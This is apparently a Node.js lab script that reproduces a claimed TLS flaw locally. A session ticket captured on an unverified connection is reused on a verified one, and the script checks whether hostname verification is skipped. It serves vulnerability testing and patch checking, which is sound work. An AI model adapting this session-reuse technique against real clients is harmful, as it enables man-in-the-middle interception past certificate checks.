// Lab 3a: CVE-2026-144277 — TLS session wrap binds claimed servername after CSI failure;
// secure resume with rejectUnauthorized: true skips checkServerIdentity and reports authorized=true!
import tls from 'node:tls';
import { createCert } from './_x509.mjs';

console.log(`Node.js ${process.version}`);

const ca = createCert({ cn: 'Shared-Trusted-CA', isCA: true });
// Server holds a CA-valid cert for wrong.example, NOT target.example
const serverCert = createCert({ cn: 'wrong.example', issuer: ca, dnsNames: ['wrong.example'] });

const server = tls.createServer({
  minVersion: 'TLSv1.2',
  maxVersion: 'TLSv1.3',
  key: serverCert.key,
  cert: serverCert.cert,
}, (s) => {
  // Keep socket open briefly so TLS 1.3 NewSessionTicket is delivered to client
  s.write('ok');
  s.end();
});

await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
const { port } = server.address();

// Step 1: Unverified probe (rejectUnauthorized: false) for target.example -> CSI fails,
// wait for the 'session' event (which carries the actual TLS 1.3 NewSessionTicket!)
const capturedSession = await new Promise((resolve, reject) => {
  const c1 = tls.connect({
    host: '127.0.0.1',
    port,
    servername: 'target.example',
    ca: ca.cert,
    rejectUnauthorized: false,
  }, () => {
    console.log(`[Conn 1 - rejectUnauthorized:false] protocol=${c1.getProtocol()} authorized=${c1.authorized} authErr=${c1.authorizationError}`);
  });
  c1.resume(); // drain so NewSessionTicket record is read
  c1.once('session', (s) => {
    c1.end();
    resolve(s);
  });
  c1.on('error', reject);
});

console.log(`[Captured session] length=${capturedSession.length}, prefix=${JSON.stringify(capturedSession.subarray(0, 26).toString('latin1'))}`);

// Step 2: Verified connection (rejectUnauthorized: true) for target.example passing capturedSession
const r2 = await new Promise((resolve) => {
  let csiCalled = false;
  const c2 = tls.connect({
    host: '127.0.0.1',
    port,
    servername: 'target.example',
    ca: ca.cert,
    rejectUnauthorized: true,
    session: capturedSession,
    checkServerIdentity(host, cert) {
      csiCalled = true;
      return tls.checkServerIdentity(host, cert);
    },
  }, () => {
    const out = {
      connected: true,
      protocol: c2.getProtocol(),
      reused: c2.isSessionReused(),
      authorized: c2.authorized,
      csiCalled,
      err: null,
    };
    c2.end();
    resolve(out);
  });
  c2.on('error', (err) => {
    resolve({
      connected: false,
      reused: false,
      authorized: false,
      csiCalled,
      err: `${err.code}: ${err.reason || err.message}`,
    });
  });
});

console.log('[Conn 2 - rejectUnauthorized:true]', JSON.stringify(r2));
console.log(`VERDICT: ${r2.connected && r2.authorized ? 'VULNERABLE (resumed unverified session as authorized=true without CSI!)' : 'PATCHED (unverified session ignored; full handshake rejected mismatched cert)'}`);

server.close();
